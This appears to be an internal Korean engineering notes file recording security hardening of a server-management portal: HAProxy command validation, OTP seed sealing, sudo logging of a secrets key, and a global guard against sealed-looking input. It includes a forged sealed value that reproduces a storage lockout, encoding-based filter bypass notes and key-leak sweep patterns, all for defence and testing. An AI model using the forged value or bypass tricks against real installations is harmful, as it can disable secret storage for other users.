    명령 칸을 비운 모든 중계 서버에 적용). 예전에는 빈 칸('')이 env 를 무시하고 내장값을 썼다 — 이제 env 를 따른다. `DEFAULTS.deploy` 에서 두 명령을 뺐다(첫 저장이 env 값을 파일에 박던 것).
  - 화면/API 로 저장 · 요청된 값은 문법의 **정규형**만 실행한다(원문을 셸로 보내지 않는다). 검증 `[sudo -n] <haproxy> -c [-q] [-V] -f {file} [-f /etc/haproxy/…]×0..4`(플래그 순서 무관 · `-f {file}` 은 한 번 ·
    실행 파일은 고정 집합 + `/opt/rh/<이름>/root/usr/(s)bin/haproxy` · `/opt/haproxy/(s)bin/haproxy`) · 재적재 `[sudo -n] systemctl reload|restart|reload-or-restart|try-reload-or-restart <haproxy 유닛>`
    또는 `[sudo -n] service <haproxy 이름> reload|restart`(템플릿 유닛은 `haproxy` 가 `@` 앞에 — 'getty@haproxy' 거절). sudo 는 정규형에서 `-n` 강제 · 길이 300 먼저 · 글자 집합 하나 · split 만(ReDoS 없음).
  - 저장(saveConfig · saveProxy) · 시험(testDeploy — 요청 본문 포함) · 상태 확인 · 배포(라우트 · provision · 만료)가 같은 함수다. **문법 밖 옛 값은 버리지도 실행하지도 않는다** — 접속 전 거절(code `deploy-cmd-invalid`) ·
    GET `/config` · `/proxies/full` 의 `deployCommands`(deploy 밖 형제 칸 — 실효 명령 · 출처 · 사유 · 형식 안내 `DEPLOY_CMD_HELP`)로 보이고, 다른 칸 저장은 '바뀌지 않은 같은 글자' 예외로 통과한다. 빈 칸 저장은 키 삭제(= 기본값).
  - **'접속 전 설정 거절' 은 스스로 낫지 않는 거절이다**: 명령(`deploy-cmd-invalid`)과 설정 파일 경로(`deploy-path-invalid` — 157회차 `haproxyCfgPathIssue`) 두 가지이고, `proxy/deploy.js isDeployConfigRefusal` 하나로
    일시 실패(접속 실패 등 — 예전처럼 지운다)와 가른다. 등록부 쪽 문구는 `registry.deployConfigRefusal` 이 만들고 기동 경고도 같은 함수를 쓴다. **새 '접속 전 거절' 을 만들면 code 를 이 집합에 넣을 것** — 넣지 않으면 철거가 열린 포트를 숨긴다.
  - **철거 보류(`teardown-pending`)는 한 방향이다**: 이 거절로 철거(삭제 · 만료)하지 못한 매핑은 지우지 않고 보류로 남긴다 — 블록에서 빠지고 공개 포트는 계속 차지한다
    (지우면 만료된 임시 접근의 HAProxy 공개 포트가 화면 밖에서 열린 채 남는 fail-open — 설계 반증 must). 상태 판정은 `registry.setMappingStatus` 하나이고, 보류에서 다른 상태로 가는 쓰기는 무시한다(false).
    빠져나가는 길은 철거에 성공한 뒤의 `removeMapping` 하나뿐이다. HAProxy 를 다시 여는 동작(Data Plane `applyMapping` · provision)은 그 전에 보류인지 먼저 거절한다 — 재적용 라우트 409 · `doProvision` ·
    `GET /rdp/:id` 409 · 게이트웨이 접속 · quick-connect 재사용 차단 · DELETE 409 · 만료 작업이 매 주기 재시도. 성공한 SSH 배포 뒤 정리(`provision.finishSshDeploy`)는 **실제로 배포한 목록**으로 판정한다(블록에 든 매핑은 지우지 않는다).
    **매핑 상태를 바꾸는 새 경로를 만들면 이 함수를 지나게 할 것.**
  - **철거 보류에는 일부러 시한을 두지 않는다**(루트 '보류에는 시한' 규칙의 의도된 예외) — 시한이 지나 지우면 위 fail-open 으로 돌아간다. 탈출구는 명령 · 경로 칸을 고치거나 비우는 것, 또는 자동 배포를 끄는 것이고,
    그러면 다음 만료 주기에 정리된다. 로그는 만료 주기당 1줄 · 접속 전 거절 경고는 같은 중계 · 같은 칸마다 5분에 한 번(프로세스 메모리 Map — 다중 프로세스 구성이면 프로세스마다 센다).
  - 매핑 오류 · 비관리자 DELETE 409 사유에는 구성 단서(env 이름 · 명령)를 싣지 않는다(관리자 판본은 `isAdminDetailUser`) · 원격 검증 · reload 출력은 6줄 · 600자로 자른다.
  - **L6 웹 SSH 창 크기**: `proxy/sshGateway.js termDim`(정수 1~1000) 하나로 shell 초기 크기(없으면 80x24)와 resize(틀린 프레임은 무시)를 고친다 — 예전에는 -1 · 1e9 · 1.5 가 대상 sshd 의 pty 요청에 그대로 실렸다.
    ⚠ 정정: 원 감사 L6 의 '동기 예외(`stream.write(null)` throw)' 는 ssh2 1.17.0 에서는 일어나지 않는다(코드 판독) — 남은 결함은 수 범위였다. ssh2 를 올리면 다시 볼 것.
  - 정정(1회차 보고): '거절된 철거는 매핑을 지우지 않는다' 는 1회차에는 명령 거절에만 해당했다(경로 거절이 빠졌다 — 반증 1회차 S-1) · '보류 매핑은 게이트웨이 접속 · quick-connect 재사용을 막는다' 는
    관리자 재적용 라우트 하나로 깨졌다(반증 1회차 R-1 재현 — 지운 매핑이 'error' 로 덮여 되살아났다). 둘 다 위 규칙으로 고쳤다.
  - **남긴 것**(반증 2회차 should — 메인 판단): S2-1 NSX 중계 다이얼(`nsx/proxy.js ensureNsxDial`)이 보류 매핑을 status 를 보지 않고 재사용한다(소비처 누락 · 실행 재현) ·
    S2-2 배포된 적 없는 매핑도 보류가 되어 설정이 문법 밖인 동안 지울 수 없는 매핑이 쌓이고, 보류 N건이면 만료 주기마다 전체 파일 동기 쓰기 N번(실행 재현 · 성능은 추정) ·
    S2-3 Data Plane 철거 실패를 성공으로 본다(기존 · 판독) · 배포 방식 전환(SSH → Data Plane) 뒤 옛 SSH 블록의 listen 잔존(추정) · `haproxyConfigPath` 는 글자만 보고 위치는 제한하지 않는다 ·
    명령 칸 변경의 감사 로그 없음 · 관리자 능동 알림 없음 · 실제 haproxy · SCL 경로 실행 미확인(컨테이너에 haproxy 없음).
- **AD 세션의 단일 세션 등록 키는 접은 키**(157회차 B1 — 합성 LDAP 재현): 세션 이름이 곧 등록 키라 같은 AD 계정을 `kim` · `KIM` 으로 따로 로그인하면 서로를 끊지 못했다(ID 공유 금지 우회).
  AD 세션은 `auth/ad.js adAccountKey` 로 등록 · 검사 · 로그아웃하고(로컬 계정은 이름 그대로) 실제 이름은 기록의 `user` 에 둔다. 업그레이드 전에 이름으로 등록된 기록은 접은 키의 기록이 없을 때만 인정한다(전원 재로그인 방지).
  남은 결정: 로그인 잠금 키 표기 갈림(P1). **세션 이름 정규화(P2)는 보류**(2026-11-20 사용자 결정) — 발급 때 이름을 정규화하면 기존 현장의 소유자 목록 · 권한 재정의 · 감사 기록 · 작성자 판정이 저장해 둔 표기와 어긋난다(이름이 열쇠인 자리의 이관이 먼저).
- **SSH · 자식 프로세스 출력은 조각마다 toString 하지 않는다**(152회차 A2 · A5 · 157회차 B4 — 실측): 여러 바이트 글자(한글 폴더 · 파일 이름)가 조각 경계(SSH 32KB · 파이프 64KB)에 걸리면 U+FFFD 로 깨진다
  (한글 폴더 2만 줄 중 18줄 — 아이실론 폴더 사용량 · dirusage 가 없는 이름을 기록). `StringDecoder` 로 잇고, 시한 · 상한으로 끊긴 결과에는 남은 조각을 붙이지 않는다(`proxy/sshExec.js` · `rma/exec.js`).
- **본문 값의 모양 검사는 `textFields` — 권한 판정(403) → 모양(400) → OTP**(163~165회차 — 목 서버 퍼징 · 실행 대조): 핸들러가 `String(v)` · `Number(v)` · `v.trim()` · 템플릿으로 받는 본문 칸에 객체 · 배열이 오면 던져 500 이었다(1,608 경로 가운데 128).
  `util/coercionTrap.js` 의 `textFields(...칸)`(미들웨어) · `rejectNonText(res, body, 칸)`(핸들러 안) · `listOrText(...칸)`(줄 목록 — 배열은 받는다)로 **상태를 바꾸기 전에** 400(`code:'not-text'` · `field` — 값은 싣지 않는다). 빠진 값 · 글자 · 수 · 불리언은 통과.
  - **순서**: 역할 · 범위 · 소유자 등급 · 계정 판정(403 · 404)이 **먼저**, 그다음 모양(400), 그다음 OTP · 재인증. 권한 판정이 복합 게이트(`ownerOtpThen` · `dangerRunGate`) 나 핸들러 안에 들어 있으면 그 판정 뒤로 옮긴다(165 — 등급이 아닌 계정이 403 대신 400 + 칸 이름을 받았다).
  - **옆 칸까지**: 문지기 칸 하나만 걸면 그 칸이 정상일 때 옆 칸의 객체가 여전히 500 이다 — 그 핸들러(와 그것이 부르는 저장 함수)가 글자로 받는 칸 전부를 건다.
  - **받는 쪽을 막았으면 읽는 쪽도**: 막기 전 판이 저장해 둔 틀린 모양은 남는다 — 목록 · 고르기 경로가 던지지 않게 한다(`net/monitor.js healStoredShapes` · `proxy/registry.js resolveProxy`). 저장 뒤 응답에서 던지면 그 뒤 조회까지 막힌다(net/monitors · remote/proxies 실례).
  - `strOf`(객체 → '')로 조용히 바꾸지 않는다('' 가 기본값 · 전체로 읽히는 칸이 있다) · 전역 오류 처리기에서 400 으로 바꾸지 않는다(157 판정 — 던진 시점에 상태가 바뀌었는지 모른다).
  - 시험: 게이트 순서는 **로그인을 켠 채 등급이 다른 계정**으로 · 퍼징은 **정상 기준 본문 + 칸 하나**로(앞 검사가 뒤 변환을 가린다). 회귀 `decide163` · `rebut165`. 남은 꼴: 배열 원소가 객체(`ids.map(String)` 류 8곳) · `POST /api/admin/agent-deploy`.

- **users.json OTP 시드는 암호화 정책에서 레코드 단위로 봉인한다**(보안 잔여 11-27 M3 — 2026-11-08 감사 D-1 · `security/secretVault.js` · `auth/auth.js` · 상세 `server/src/security/CLAUDE.md` ·
  회귀 `server/test/secResidual1127TotpSeal.test.js` 35건 · 변이 37 중 36 + 23/23):
  - users.json = `SECRET_FILES` + 파일 한정 필드(`USER_SECRET_FIELDS` — totpSecret · totpPendingSecret). load/save 는 `openRecordFields`/`sealRecordFields`(auth.js)이고 **일반 경로(open/sealSecretsDeep)는 쓰지 않는다**.
    정책 전환 · 흔적 · 0600 점검 · 화면 '적용 대상 파일' 목록 · 평문 점검(secretScan 이 파일 한정 필드를 센다)이 같은 등록을 본다. 평문 정책은 바이트 동일.
  - **원 감사 권고(전역 `SECRET_FIELDS` + 일반 경로)를 택하지 않은 이유 3가지**: ① 일반 경로는 키 없음 · 잠금에서 비밀 파일 저장을 거절한다(22회차) — users.json 은 로그인 카운터 · tokenVersion · 비밀번호 변경이
    같은 파일이라 로그인 · 비밀번호 변경 저장이 막힌다 ② 복호 실패를 '' 로 열어 다음 저장이 암호문을 지운다 ③ 시드가 '' 가 되면 OTP 전용 계정이 비밀번호 경로로 내려간다.
  - 복호 실패 시드는 **암호문 그대로** 메모리에 둔다 — 지우지 않음 · 비밀번호로 내려가지 않음 · 소비처 `isSealed` 가드(`OTP_SEED_UNREADABLE` 은 실패로 세지 않음) · TOTP 시드는 엄격 base32
    (관대한 해석은 봉인 문자열의 글자로 키를 만들어 users.json 을 가진 사람이 코드를 계산할 수 있었다). 잠금 · 키 없음에서도 시드를 바꾸지 않는 쓰기는 디스크 원문을 승계하고, 새 시드만 `newSecretSealIssue` 로 미리 거절한다.
  - **키 확인 값**(설계 반증 M-1 — 콘솔 도구가 포탈과 다른 키로 봉인하면 재시작 뒤 복구하려던 관리자가 잠긴다): 포탈이 자기 키로 봉인한 상수를 `CONFIG_DIR/secrets-keycheck` 에 **비동기로** 쓰고
    (scrypt 를 libuv 스레드에서 — 이벤트 루프 미차단), 콘솔 도구는 `disallowKeyCreation`(키 생성 · 키 확인 값 쓰기 · 자동 봉인 없음) 상태에서 그 값을 자기 키로 열어 **같은 키일 때만** 새로 봉인한다.
    HMAC 이 아니라 같은 KDF 강도의 봉인 상수인 이유: 빠른 검증값은 약한 SECRETS_KEY 의 오프라인 대입 비용을 낮춘다. ⚠ 콘솔 도구 모드가 아닌 프로세스는 '포탈' 로 본다 — **키를 쓰는 새 독립 실행 스크립트는 `disallowKeyCreation()` 을 부를 것**.
  - 반증 1회차(재현 3건): M-1 흔적 판정(`encryptionEvidence`)은 users.json 을 **파싱해 시드 칸만** 본다(파싱 못 하면 원문 정규식 — 보수 쪽). 원문 정규식이면 범위 admin 이 자기 표시 이름을
    봉인 모양으로 바꾸기만 해도 정책 파일 없는 평문 설치가 정책 잠금이 됐다. M-2 root 소유 래퍼(`packaging/offline/release-verify-lib.sh vp_launcher_secrets_key` — 링크 · FIFO · 64KB 초과 거절 · 한 번 열기)가
    root:root portal.env 의 SECRETS_KEY 를 **환경으로** 넘긴다(명령줄 금지 · 권한 내림은 runuser → setpriv `vp_as_user` — git 소스 래퍼도 같은 사본 · 해석 사본 `vp_env_key_value` 3벌은 글자 동일 + JS `parseSecretsKey` 와 같은 입력 대조).
    ⚠ 정정(G2 후속 — 아래 절): 이 줄은 원래 'git 소스 래퍼는 `sudo --preserve-env=SECRETS_KEY`' 를 규칙으로 적었다 — sudo 기록에 키가 평문으로 남는 방식이었다.
    M-3 봉인 흔적이 있는데 키가 없으면 포탈 · 도구 · 복원 예약 경고 · 자가 점검 · 콘솔 메뉴가 `KEY_LOST_GUIDE`(SECRETS_KEY_LOST=true 로 한 번 재시작)를 싣고, 복호 실패 안내는 프로세스 · 키 상태별로 갈린다(`seedOpenFailureHint`).
  - **22회차 D-9 의 '원문 정규식 흔적' 은 사용자가 쓸 수 있는 칸이 있는 파일에서는 권한 경계 문제다**(범위 admin → 전 법인 잠금). users.json 은 파싱으로 고쳤고, G2 후속 [7] 에서 **모든 SECRET_FILES** 로 일반화했다(아래 절 — 판정 코어 `fileTextHasSealed` 하나).
  - 정정: (a) 감사 · 설계 단계의 'openSecretsDeep 는 키 이름과 무관하게 복호한다' 는 틀렸다 — 21회차 M-2 이후 비밀 칸만 연다. (b) 구현 보고의 'portal.env 를 못 읽어도 키 확인 값이 맞으면 진행' 은
    키 파일 설치에서만 참이었다(env 키 설치는 도구에 키가 없어 등록 0 — 반증 재현). (c) 1차 거절 문구 '기존 OTP 로그인은 그대로 됩니다' 는 키 분실 계정에는 거짓이었다(이제 그 계정 시드를 열 수 있을 때만 붙인다).
    (d) 설계의 '기동 경로라 요청 경로 정지 아님' 은 틀렸다 — warnIfNoOtpAdmin 조건이 아니면 첫 요청이 salt 마다 scryptSync 를 돈다(서로 다른 salt 가 4개를 넘으면 다음 저장에서 세션 키로 재봉인 — `sealRecordFields`).
    (e) 설계의 'migrate 가 세션 키 하나로 정리' 도 틀렸다(migrate 는 재사용한다 — 정리는 (d) 의 갈래가 한다).
  - **남긴 것**: ~~다른 SECRET_FILES 의 흔적 판정은 여전히 원문 정규식(범위 계정이 쓸 수 있는 이름 칸이 있는지는 미확인 — 다음 점검 첫 후보)~~ → **확인 · 수정(G2 후속 [7])**: 있었다 —
    operator 의 quick-connect 매핑 이름(remote-access.json)으로 같은 잠금이 재현됐고, 이제 모든 SECRET_FILES 가 봉인 칸 값만 본다(아래 절) · 평문(기본) 정책과 중앙이 받은 엣지 사본(`central/agentConfig.js`)의
    평문 시드(반증 S-3 · S-7 — 메인 판단) · 웹 사용자 관리에 `otpUnreadable` 표시 없음 · Windows 패키지의 SECRETS_KEY · SECRETS_KEY_LOST 전달 미확인 · 반증 2회차 should 5건(S-A 키 파일 읽기 오류 갈래에
    KEY_LOST_GUIDE 를 싣지 않는다는 시험 없음 · S-B git 소스 래퍼의 링크 portal.env 검사 시험 없음 · S-C Windows 에서 쓸 수 있는 OTP 복구 명령 안내가 사라짐 · S-D 도구가 portal.env 를 못 읽은 상태에도 '키가 없습니다' ·
    S-E 실행 중인 포탈의 실제 환경에서 키를 얻는 설계 제안).
  - **G2 후속(2026-12-05 — 통합 점검 2차 [6] · [7], 반증 통과 · 재현)**:
    - **[6] 권한을 sudo 로 내리면 키가 sudo 기록에 남는다**(이 브랜치가 만든 결함 — 107b3e8a): git 소스 래퍼(otp-enroll.sh · user-admin.sh)의 root 분기가 `sudo -u … --preserve-env=SECRETS_KEY` 였다.
      sudo 는 `--preserve-env=목록` 을 명령줄의 `VAR=값` 과 같은 경로로 정책 플러그인에 넘기고 기록 줄의 `ENV=SECRETS_KEY=<값>` 으로 남긴다(sudo 1.9.15p5 실측 — /var/log/secure · journald ·
      원격 syslog 면 호스트 밖. 대조: `sudo -E` 는 ENV= 를 남기지 않았다 · Rocky 9 의 1.9.5p2 는 직접 실행하지 않음 — 추정). 주석 셋과 위 규칙 줄의 '환경이라 sudo 로그에 안 남는다' 는 틀렸다
      (/proc cmdline 에 안 남는다는 것만 맞다). 이제 `vp_as_user`(runuser → setpriv — 라이브러리 · 두 래퍼 글자 같은 사본)로 내리고, 둘 다 환경을 그대로 넘기므로 root 셸 export 는
      `vp_env_scrub` 이 허용 목록(PATH · TERM · LANG · LANGUAGE · LC_* · TZ · SECRETS_KEY · SUDO_USER)만 남긴다(sudo env_reset 이 하던 몫 — SUDO_USER 는 반증 S-1 로 더했다, 아래). 실측(util-linux 2.39.3 · 가짜 /dev/log · 격리 마운트 이름공간):
      runuser -u(--login 없음)는 export 된 키를 넘기고 HOME · USER · LOGNAME 만 대상 계정 것으로 바꾸며(정정 — 처음 'SHELL 도' 라 적었으나 셸을 쓰지 않아 SHELL 을 세우지 않는다: 반증 N-4 실측) 기록은 PAM 세션 줄(`session opened for user nobody … by (uid=0)`)뿐 ·
      setpriv 는 환경을 그대로 넘기고 아무것도 기록하지 않는다(HOME 은 root 것 그대로 — 정리 대상). 키는 어느 조상 프로세스 명령줄에도 없다. `--pty`(터미널) 경로는 정정 — 처음 '이 컨테이너가 pty 를 만들지 못해
      실측하지 못했다' 고 적었으나 python `pty.fork()` 로 실측된다(반증 N-4): 부모 tty 와 다른 새 pty · 종료 코드 그대로 · 키 전달(G3c 가 고정). 규칙: **키를 다루는 권한 내림에 sudo 를 쓰지 않는다**(`--preserve-env=…SECRETS_KEY` · sudo 줄의 `SECRETS_KEY=` · `env … SECRETS_KEY=` 는
      소스 스윕이 막는다). 회귀 `server/test/secResidual1127G2Sudo.test.js`(스윕 · 사본 대조 · 실제 래퍼 실행 · 가짜 /dev/log 기록 — root 전용 두 건은 CI 일반 계정에서 건너뜀 · 변이 10/10).
    - **[7] 봉인 흔적 판정은 모든 SECRET_FILES 에서 봉인 칸 값만**(재현): users.json 밖의 파일은 원문 정규식이라 operator(`remote.access` 기본 권한)의 quick-connect 매핑 이름
      'enc$1$aes-256-gcm$15$x' 한 줄(remote-access.json)이 정책 파일 없는 평문 설치를 unavailable · locked 로 만들었다 — 장비 비밀 저장 · 기존 평문 비밀이 든 파일 재저장 · 매핑 삭제 저장 ·
      OTP 새 키 발급이 전부 SECRETS_POLICY_UNAVAILABLE(정정 — 처음 '재시작 뒤' 라 적었으나 실행 중에도 흔적 기억 시한(30초) 안에 잠겼다: 반증 N-5 재현 · 흔적 판정은 정책 파일 · 신뢰 사본이 없을 때, 암호화 정책인데 키가 없을 때(새 키를 만들지 않음), 콘솔 도구의 키 없음 안내에서 돈다). 판정 코어를 `secretVault.js fileTextHasSealed(name, text)` 하나로 일반화했다:
      칸 = `sealedFieldsOf(name)` — 일반 파일은 SECRET_FIELDS ∪ FILE_EXTRA_SECRET_FIELDS[파일](sealSecretsDeep · migrateSecretFiles 와 같은 집합 · 어느 깊이든 **객체의 키**만 · 배열 원소는
      봉인하지 않으므로 보지 않는다), users.json 은 레코드 칸(M3 반증 1회차 그대로). 원문에 봉인 모양이 없으면 파싱하지 않고(평문 설치 비용 불변), 파싱 실패는 원문 정규식(보수 쪽),
      순회는 재귀 없이. 진짜 봉인 값이 봉인 칸에 있으면 그대로 잠근다(키 분실 · 정책 유실 — 시험이 파일별로 고정). **새 봉인 칸(파일 한정 칸 · `sealSecret` 직접 호출)은 FILE_EXTRA_SECRET_FIELDS 에**
      넣을 것 — 회귀 `server/test/secResidual1127G2Evidence.test.js` G8 이 소스(봉인 호출이 넘기는 칸 · `sealSecret` 직접 호출처 등록표)와, G8b 가 실제 암호화 저장본과 판정 칸을 대조한다
      (변이 13 중 12 잡힘 — 남은 1건은 원문 사전 거름 제거로 판정이 같은 동치 변이). 한계(정정 — 반증 S-3): 처음 '관리자가 **진짜 비밀 칸**에 봉인 모양 글자를 넣으면 여전히 흔적' 이라 적었으나 틀렸다 —
      그 칸에 쓰는 주체는 관리자만이 아니라 엣지 자기등록(공유 CENTRAL_TOKEN 이면 아무 엣지 — collectorToken → collectors.json token) · 범위 admin(guest-scans guestPass)도 있었고,
      결과는 정책 잠금보다 큰 `_keyMissing`(모드와 무관하게 모든 비밀 저장 거절 · 화면으로 되돌릴 수 없음)이었다. 이제 입력에서 400 으로 거절한다(아래 S-3).
      이미 디스크에 든 값은 여전히 흔적이다(봉인 칸이라 진짜 봉인과 구별할 수 없다 — 복구는 아래 S-3) · JSON 을 손으로 고쳐 '$' 를 \u0024 로 쓴 봉인은 사전 거름이 보지 않는다(저장 경로는 그렇게 쓰지 않는다).
    - **반증(2026-12-06 — must 0 · should 3 · nit 6) 반영**:
      - S-1 감사 기록의 호출자: 허용 목록에 SUDO_USER 가 없어 `user-admin.js audit()` 의 '(sudo:이름)' 이 사라졌다(root 소유 래퍼 경로와도 어긋남) — 남긴다(세 사본 · 라이브러리 원본 대조 유지).
        G3b(root)가 실제 메뉴로 계정을 만들어 audit.ndjson 상세 끝의 '(sudo:alice)' 와 비밀번호 미기재를 본다.
      - S-2 `vp_as_user` 실패 닫힘(runuser · setpriv 둘 다 없음 → 126 · 명령 미실행)을 root 없이 도는 함수 단위 시험으로 고정(G2c — 가짜 PATH 세 갈래 · 세 사본). 변이 `return 126 → "$@"` 가 잡힌다.
      - N-1 runuser · setpriv 는 root 셸 umask 를 그대로 넘긴다(sudo 는 022 와 합집합) — scrub 이 `umask | 022` 로 합친다(더 엄격한 값은 그대로).
      - N-2 compgen 이 없는 bash 면 scrub 이 아무것도 못 떼고 rc 0 이었다 — 이제 실패(rc 1)하고 래퍼가 `vp_env_scrub || exit 126` 으로 내리지 않는다(실패 닫힘).
      - N-3 scrub 지역 변수(`n` · `_d` · `_f`)와 같은 이름의 root export 가 안 떼어졌다 — `__vp_scrub_*` 로 바꿨다. N-4 · N-5 는 위 [6] · [7] 의 정정.
      - N-6 G8 소스 대조가 이름공간 들여오기(`import * as V` · `V.sealSecret(`) · 동적 import 의 멤버 호출 · 구조 분해 별칭 · 값으로 꺼내기를 보지 않았다 — 넷 다 대조에 넣었다(지금 위반 0).
      - ~~남긴 것: root 소유 래퍼(`vp_write_launcher`)는 scrub 이 없다 — sudo 로 불리는 전제(env_reset)라 `su -` 셸에서 직접 부르면 root export 가 서비스 계정으로 간다(기존 동작 · 이 수정 범위 밖).~~
        → **닫음(반증 2회차 반영 — 아래)**: 실행 래퍼도 내리기 바로 전에 같은 scrub(세 번째 사본)을 부른다 · G3d 가 root 셸(umask 0000 · root 전용 export · 함수 가림)에서 sudo 없이 불러 확인한다.
    - **S-3 신뢰 경계 입력의 봉인 모양 값은 400 `SEALED_INPUT`**(기존 결함 — 반증 실제 라우트 재현: 엣지 한 대의 `collectorToken:'enc$1$aes-256-gcm$15$x'` 한 줄 →
      collectors.json token → 다음 읽기에서 `_keyMissing` → 다른 엣지 자기등록 · 모든 비밀 저장 500/거절):
      - 판정 코어는 `secretVault.js sealedInputPath(body)` 하나 — 칸 = `inputSecretKeys()`(SECRET_FIELDS ∪ 모든 FILE_EXTRA_SECRET_FIELDS 칸 ∪ 본문 별칭 `INPUT_ALIAS_FIELDS`:
        `rmaPassword` → rma-agents.json password · `iloPassword` → idrac-scan-ranges.json ilo.password — 반증 2회차 R-1) · 값이 문자열이면 앞 공백을 뗀 `isSealed` · 배열이면 첫 원소 머리(저장 경로의 String() 강제가 같은 글자를 만든다) ·
        어느 깊이든 객체 키 · 순회는 재귀 없이 · 지금 경로 위의 틀만 든다(깊이 2만 · 20만 행 · 4MB 넓은 본문 힙 시험) · 응답은 칸 경로만(값 미기재) · 콘솔 경고는 경로 · 칸별 1분에 한 번.
      - 가져오기 본문(`csv` 칸 · 경로에 `/import` 가 있는 `text` · `content` 칸)은 글자 한 칸이라 칸 이름으로 보는 판정에 걸리지 않았다(v3.123 재현 — iDRAC CSV 한 줄 → 재시작 뒤 평문 포탈의 비밀 저장이 모두 거절) → 그 글자 안에 'enc$1$' 이 있으면 같은 400(`importTextField`). **라우트가 읽는 그대로** 본다 — 따옴표로 쪼갠 칸 · 배열로 감싼 글 · JSON 탈출이 지나갔다(재현 · 18개 경로). 원문에 봉인 글자가 없으므로 사전 거름(clean)보다 먼저 본다.
      - 배선 `security/sealedInput.js`: 전역 JSON 파서 바로 뒤 · 모든 /api 라우터 앞에 `sealedInputGuard()` 한 번 + 전역 · BIG_JSON 파서의 `verify: sealScanVerify`(원문에 'enc$1$' 도 `\u` 탈출도
        없고 utf-8 이면 순회하지 않는다 — JSON 의 다른 탈출은 이 여섯 글자를 만들지 못한다 · utf-8 이 아닌 문자 집합은 순회 — utf-7 의 '+ACQ-' 가 '$' 를 감춘다.
        정정(반증 2회차 R-5): 처음 'utf-16/32 는 순회' 라 적었으나 utf-32 는 body-parser 1.20 + iconv-lite 0.4 가 몰라 순회 전에 415 로 끝난다.
        정정(반증 3회차 T-5 — 실측): 2회차 정정 주석의 'latin1 류를 받는다' 도 틀렸다 — body-parser 1.20.9 JSON 파서는 'utf-' 로 시작하지 않는 문자 집합을 415 로 끝낸다(latin1 · iso-8859-1 · us-ascii 415,
        utf-7 · utf-16le 200 — 남는 것은 utf-7 · utf-16). verify 의 '의심' 판정은 그대로 무해). 전역 파서보다 먼저 마운트되는 자기 파서 라우터는 둘뿐이고
        (`routes/collector.js` · `routes/bmEvents.js` — 시험이 목록을 고정) 비밀 칸을 쓰는 곳은 수집기 `/idrac-scan`(중앙이 보낸 iDRAC · iLO 비밀번호 → 엣지 idrac.json) 하나라 자기 파서에 verify 를 붙이고
        핸들러 첫 문장에서 `rejectSealedInput`(같은 판정 · 제외 목록 없음)을 부른다 — 라우트 선언의 게이트 목록은 API 문서 생성기가 읽으므로 입력 검사를 거기 넣지 않는다.
      - (a) 전수: 본문이 SECRET_FILES(37개) 비밀 칸으로 가는 경로 중 낮은 신뢰는 엣지 자기등록(`/api/central/register-collector` collectorToken) · 범위 admin(`PUT /api/admin/security/guest-scans` guestPass) ·
        중앙 → 엣지(`/api/collector/idrac-scan`). 엣지 push(inventory 등 BIG_JSON)는 SECRET_FILES 에 쓰지 않지만 전역 배선이 함께 덮는다. 나머지는 전 법인 관리자 등록부 라우트다.
        정정(반증 2회차 R-1 — 재현): '전수' 라 했으나 본문 별칭 `iloPassword`(전 법인 관리자 `PUT /api/admin/idrac/scan-ranges` → idrac-scan-ranges.json ilo.password)가 빠져
        200 + 저장 → 재시작 뒤 설치 전체 비밀 저장 정지였다. 이제 별칭에 넣었고, 손으로 맞추던 별칭 목록을 시험 I6 이 소스 대조로 고정한다(본문에서 읽는 비밀류 칸 이름 전부 = 거름 목록 ∪ 사유를 적은 검토 목록).
      - (b) 전역 미들웨어를 고른 근거: 라우트별로 넣으면 새 라우트가 빠뜨릴 때 같은 결함이 재발한다 · 정상 입력이 봉인 접두로 시작할 이유가 없다 · 저장 층 검사는 암호화 정책이 봉인 값을
        그대로 다시 쓰는 것과 구별할 수 없다 · 입력에서 복호해 확인하는 방식은 요청마다 scrypt(서비스 거부)와 키 생성 부작용이 있어 버렸다.
        봉인 값을 정당하게 싣는 경로를 먼저 찾았다: 백업 복원은 디스크의 아카이브 이름만 받는다(본문 아님) · 엣지 설정 사본(`agent-config`)은 파일 이름 키 아래 문자열이라 걸리지 않는다(200 시험) ·
        **vCenter 등록부 JSON 가져오기**(`/api/admin/vcenters/import` — 같은 포탈의 암호화된 vcenters.json 을 화면에서 올리는 경로 · 전 법인 admin + csvPerm)만 걸려 제외했다.
        로그인(`/api/auth/login`)은 아무 파일에도 쓰지 않아 제외(그런 글자로 시작하는 기존 비밀번호를 400 으로 잠그지 않게). 제외 목록 `SEALED_INPUT_SKIP` 은 시험이 그대로 대조한다(넓히면 시험 · 이 줄을 함께).
        iDRAC · 할당 JSON 가져오기는 화면에 JSON 경로가 없어 거절 쪽에 남겼다(시험).
      - (c) 한계: CSV 글 가져오기(`{csv:'…'}` 본문 — 전 법인 관리자) · JSON 이 아닌 본문(원문 · multipart) · WebSocket · 쿼리 문자열 · 엣지가 중앙 응답에서 받는 값(중앙 신뢰)은 이 판정을 타지 않는다.
        본문 별칭(`INPUT_ALIAS_FIELDS`) — 본문 칸 이름이 저장 칸과 다른 새 라우트는 여기에 더하고, 저장하지 않는 비밀류 이름(불리언 표지 · 원격 파일로만 가는 값)은 I6 검토 목록에 사유와 함께 적는다.
      - 이미 위조 값이 디스크에 있는 설치: 키 없음 · 정책 잠금 문구가 이제 **봉인 값이 든 파일 이름**과 위조 값 안내(`FORGED_SEAL_GUIDE`)를 싣는다. 복구 = `SECRETS_KEY_LOST=true` 로 한 번 재시작
        (키가 생기고 위조 값은 열리지 않아 빈 값) → 정책 파일이 없던 설치는 설정 › 자격증명 저장 방식에서 방식을 한 번 저장(그 전에는 새 키 파일이 흔적이라 정책 잠금) → 그 항목의 비밀을 다시 입력하거나 항목 삭제 →
        env 줄 제거. 정책 파일이 있는 평문 설치는 재시작만으로 저장이 돌아온다(시험 I5 · I5b — 단계마다 실제 자식 프로세스).
      - 회귀 `server/test/secResidual1127G2Input.test.js`(I1 판정 · I2 배선 단위 · I3 평문 포탈 실제 HTTP — 자기등록 · 탈출 · utf-16 · BIG_JSON · guest-scans · /idrac-scan · I3b 암호화 포탈의 vCenter 가져오기 왕복 ·
        I4 정적 배선 · I5/I5b 복구) · 반증 반영 변이 38/38 잡힘(래퍼 12 · 입력 22 · 흔적 대조 4 — `secResidual1127G2Sudo` · `G2Input` · `G2Evidence`).
        정정(반증 2회차 R-5): 커밋 170e3767e 본문은 '입력 25/25' 라 적어 이 줄과 수가 달랐고, '전부 잡힘' 은 과대였다 — 반증이 만든 입력 변이 MI1(맨 배열 본문 건너뜀) ·
        MI3(utf-16 만 의심) · MI17(배열 머리 앞 공백 무시)이 살아남았고 MI1 은 실제 라우트 잠금을 다시 열었다(assignments/import — 재현).
